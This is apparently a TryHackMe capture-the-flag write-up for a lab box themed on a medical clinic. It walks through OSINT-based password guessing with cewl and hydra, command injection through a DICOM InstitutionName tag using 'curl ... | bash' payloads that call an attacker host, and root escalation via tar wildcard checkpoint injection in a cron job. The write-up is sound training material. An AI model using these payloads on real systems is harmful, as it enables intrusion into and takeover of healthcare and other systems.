# TryHackMe — SQ3: Doctor's Orders

## 1. Recon

```
nmap -Pn -sT -p- --min-rate 3000 10.48.134.253
```

```
22/tcp    open  ssh
8080/tcp  open  http-proxy   (gunicorn)
11112/tcp open  dicom
```

SSH was public-key only, so no point touching it. The portal at `http://10.48.134.253:8080/` is "The CypherCreek Cyberspace" — a cluster of fake social sites: Town Cryer, PeakBook, Trekkie, Handle Hunter, Gazette, Guestbook. 11112 is clearly DICOM, which tells you where this is headed before you've opened a single page.

## 2. OSINT — who's watching the clinic

`/towncryer/members` lists 12 users. One stands out immediately — `RidgeRunner_84`:

> Location: *The quiet end of town* · Occupation: *Independent contractor*
> Interests: *Long walks, local history, and other people's business*

His three posts give away everything you need:

- Thread 5, "Ridge Trail conditions": *"Nobody knows the back paths round Clinic Road better than me these days... You'd be amazed what you pick up just walking past the same windows every night. Some folk really should close their blinds."* — this is a guy stalking the clinic on foot.
- Thread 4, "Cobble's Bakery appreciation": *"...best cherry pie in the county ... even named my old cabin dog after my fav dessert, #cherrypie, rest her paws."* — the loved word.
- Thread 7, "Password managers": *"I've used the same login for years and it's served me fine everywhere I go... Never written down, never forgotten."* He also hands you the method in the same thread, under the handle `F1r3wall_Phil`: scrape a member's public posts into a wordlist, and you'll have their login in minutes — *"Folks pick a word they love, slap a year on the end."*

`/handlehunter?handle=RidgeRunner_84` cross-references the handle across the fake sites:

| Site | Status |
|---|---|
| The Town Cryer | FOUND |
| Trekkie | FOUND (`/trekkie/athlete/RidgeRunner_84`) |
| PeakBook | Private network — members only |
| Creek Gazette / Library | not found |

Trekkie shows four night walks on Clinic Road (28 Oct 02:15, 31 Oct 23:40, 04 Nov 03:05, 08 Nov 04:20) — corroborating the stalking and, usefully, giving a year range for the password mangle.

## 3. Cracking the reused login

```bash
cewl -d 2 -m 3 --lowercase -w recon/words.txt http://10.48.134.253:8080/towncryer/
# 932 words; grep confirms: cherrypie, cherry, pie, dog, cabin, ridge
```

Mangled the base words (`recon/mangle.py`): capitalise, append 2- and 4-digit years (1960–2026 and 00–99) plus common endings (`""`, `!`, `!!`, `1`, `12`, `123`, `@`, `#`, `?`, `01`) → 18,425 candidates in `recon/mangled_stage1.txt`.

The PeakBook login is a plain POST to `/peakbook/` with `login` / `password` fields, failing with `Incorrect email/username or password.` — matches the room's intended `hydra` command. Brute-forced it with a small threaded checker (`recon/quickcheck.py`):

```
FOUND: Cherrypie1991
```

Capitalised favourite word + meaningful year — exactly the pattern Phil described. The `hydra` equivalent that would also work:

```bash
hydra -l RidgeRunner_84 -P recon/mangled_stage1.txt 10.48.134.253 -s 8080 -f \
  http-post-form "/peakbook/:login=^USER^&password=^PASS^:Incorrect email/username or password"
```

## 4. Looting PeakBook — the AE title

Logged in as the attacker, `Ben Dit` ("bandit"). Profile: *"I get things done. Discretion guaranteed. Don't ask questions you don't want the answers to."* Friends: Dr Will Wellby, Ivy Sterling, Kev Malone.

`/peakbook/messages/11` is the extortion thread with Dr Will. Ben's leverage: *"You keep that imaging system talking to me, and your patients' blood work stays off the town forum."* He walks Will through it directly — *"Go to the X-ray console... Configuration -> DICOM -> Destinations... There's an entry for the County PACS... Photograph the whole screen... Don't crop anything. Tonight."*

Will complies: *"I opened the screen you said and photographed the whole thing."* — attachment.

`/peakbook/attachment/13` is a 4400×2800 PNG of the RadiantView Modality Console v4.2 (Hayward Family Clinic, XR-ROOM-1):

| Field | Value |
|---|---|
| Called AE Title (destination) | `[REDACTED]` |
| Calling AE Title (this device) | `HAYWRD_XR1` |
| Host / Port | `10.81.79.225 : 4242` (internal) |
| Station Name | `XR-ROOM-1` |
| Transfer Syntax | Implicit VR LE |

Footnote on the screen itself: *"The destination must accept this exact Called AE Title or the association is rejected ('Called AE Title Not Recognized')."* Straight-up handing you the answer to C-ECHO against the PACS.

## 5. Breaking into the PACS

`recon/echo.py` (my `pynetdicom` stand-in for `echoscu`):

```
[+] Association Accepted
[+] C-ECHO status: (0000,0900) Status US: 0     # 0x0000 Success

# control: same calling AE, wrong called AE
[-] Association rejected/refused: True
```

Confirms the exact-Called-AE-Title requirement from the footnote. Fingerprinting (`recon/fingerprint.py`) shows it accepts C-ECHO and C-STORE (CT + Secondary Capture), while C-FIND comes back empty/aborted — matching the room's description of an OFFS `storescp` storage receiver. So C-STORE is the only lever available.

## 6. Foothold — C-STORE command injection

Spun up a listener (`recon/srv.py` — just an HTTP server that accepts GET and POST-to-file). `recon/scan_tags.py` builds 15 minimal Secondary Capture objects, each carrying

```
x;curl -s http://192.168.145.166:8000/HIT_<Field>;
```

in a different DICOM attribute, then C-STOREs each one. All 15 returned status 0x0000, but only one produced a callback:

```
10.48.134.253 - - "GET /HIT_InstitutionName HTTP/1.1" 404 -
```

`InstitutionName` (0008,0080) is dropped unquoted into a shell command somewhere in the receiver pipeline. Everything else — StationName, PatientName, StudyDescription, ProtocolName, etc. — was inert.

Weaponised payload in the same tag:

```
x;curl -s http://192.168.145.166:8000/c|bash;
```

`www/c` ran:

```
uid=116(orthanc) gid=123(orthanc) groups=123(orthanc)
orthanc
tryhackme-2404
```

```
/var/lib/orthanc/user.txt → [REDACTED]
```

(`/var/lib/orthanc` is `drwxr-x--- orthanc:orthanc` — readable as the service user. Flag name is a direct nod to the vulnerable field, nice touch.)

## 7. Root — tar wildcard injection

Enumerating as `orthanc` turns up a root cron job:

```
/etc/cron.d/orthanc-backup:
*/5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh >/dev/null 2>&1

/opt/cypher-imaging/bin/backup-archive.sh:
#!/bin/bash
cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

`/var/lib/orthanc/archive` is writable by `orthanc`, and the unquoted glob expands straight into `tar`'s argument list — the classic GTFOBins checkpoint trick. Planted:

```bash
cd /var/lib/orthanc/archive
curl -s http://192.168.145.166:8000/exploit.sh -o exploit.sh && chmod +x exploit.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh exploit.sh'
```

`exploit.sh`:

```sh
cp /root/root.txt /var/lib/orthanc/archive/root_flag.txt
chmod 644 /var/lib/orthanc/archive/root_flag.txt
id > /var/lib/orthanc/archive/.pwned
```

Planted at 16:05 UTC, cron tick at 16:10 UTC:

```
-rw-r--r-- 1 root root 31 16:10 root_flag.txt
-rw-r--r-- 1 root root 39 16:10 .pwned
```

```
root_flag.txt → [REDACTED]
.pwned        → uid=0(root) gid=0(root) groups=0(root)
```

Full root.

---

**Chain summary:** OSINT on fake social-network posts → reused/mangled password cracked on a second site → extorted screenshot leaks the AE title needed to get past DICOM's "Called AE Title Not Recognized" check → unsanitized DICOM tag (`InstitutionName`) injected into a shell command on the PACS receiver for a foothold as `orthanc` → `tar` wildcard injection in a root cron job for full root.
